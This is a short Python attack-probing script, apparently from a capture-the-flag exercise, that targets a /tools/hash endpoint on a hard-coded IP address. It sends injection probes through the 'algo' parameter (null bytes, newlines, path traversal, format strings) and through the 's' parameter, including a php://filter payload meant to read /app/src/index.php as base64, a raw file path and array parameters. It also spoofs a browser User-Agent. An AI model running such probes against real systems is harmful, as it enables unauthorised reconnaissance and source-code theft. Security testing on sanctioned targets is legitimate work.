# -*- coding: utf-8 -*-
"""Test /tools/hash with correct params (algo, s) + algo injection probes."""
import re, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0"})


def show(label, **params):
    r = S.get(BASE + "/tools/hash", params=params, timeout=20)
    t = re.sub(r"<style[^>]*>.*?</style>", "", r.text, flags=re.S)
    m = re.search(r"<main.*?</main>", t, flags=re.S)
    body = m.group(0) if m else t
    body = " ".join(body.split())
    print("%-34s %s | %s" % (label, r.status_code, body[:300]))


print("=== baseline")
show("algo=md5 s=abc", algo="md5", s="abc")
show("algo=sha1 s=abc", algo="sha1", s="abc")
show("algo=sha256 s=abc", algo="sha256", s="abc")
show("algo=sha512 s=abc", algo="sha512", s="abc")
show("no algo", s="abc")
show("no s", algo="md5")

print()
print("=== algo escape attempts")
for a in ["md5 ", "MD5", " md5", "md5\x00", "md5%s", "nope", "0", "", "[]",
          "md5,sha1", "md5\x0asha1", "../md5", "*"]:
    show("algo=%r" % a, algo=a, s="abc")

print()
print("=== s with php filter / path")
show("s=php://filter", algo="md5", s="php://filter/convert.base64-encode/resource=/app/src/index.php")
show("s=file path", algo="md5", s="/app/src/index.php")
show("s=array", algo="md5")
r = S.get(BASE + "/tools/hash?algo=md5&s[]=a&s[]=b", timeout=20)
t = re.sub(r"<style[^>]*>.*?</style>", "", r.text, flags=re.S)
m = re.search(r"<main.*?</main>", t, flags=re.S)
print("s[]=a,b ->", " ".join((m.group(0) if m else r.text).split())[:400])
